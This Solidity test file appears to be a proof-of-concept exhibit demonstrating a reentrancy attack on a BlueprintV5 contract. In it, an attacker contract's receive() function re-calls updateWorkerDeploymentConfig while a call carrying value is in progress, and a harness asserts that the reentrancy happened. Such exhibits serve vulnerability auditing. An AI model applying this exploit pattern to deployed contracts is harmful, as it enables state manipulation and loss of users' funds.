// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../../src/BlueprintV5.sol";

contract Attacker_9114_L02b1_r2 {
    BlueprintV5 public bp;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function setTarget(address _token, bytes32 _pid, bytes32 _rid) external {
        token = _token;
        projectId = _pid;
        requestID = _rid;
    }

    function doAttack(string memory cfg) external payable {
        (bool ok,) = address(bp).call{value: msg.value}(
            abi.encodeWithSelector(bp.updateWorkerDeploymentConfig.selector, token, projectId, requestID, cfg)
        );
        require(ok, "outer call failed");
    }

    receive() external payable {
        if (!reentered) {
            reentered = true;
            bp.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant-config");
        }
    }
}

contract Exploit_9114_L02b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // admin setup: payment token + update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        // attacker contract becomes a deployment owner via createAgentWithToken
        Attacker_9114_L02b1_r2 attacker = new Attacker_9114_L02b1_r2(blueprint);
        _attacker(address(attacker));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        mockToken.mint(address(attacker), 1000e18);
        vm.startPrank(address(attacker));
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 pid = keccak256("attacker-project");
        bytes32 rid = blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
        vm.stopPrank();
        attacker.setTarget(address(mockToken), pid, rid);

        // worker picks up the request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        // attack: dust-value call, receive() reenters with zero value
        attacker.doAttack{value: 1 ether}("outer-config");

        // harmful outcome: reentrant overwrite happened
        assertTrue(attacker.reentered(), "no reentrancy occurred");
    }
}
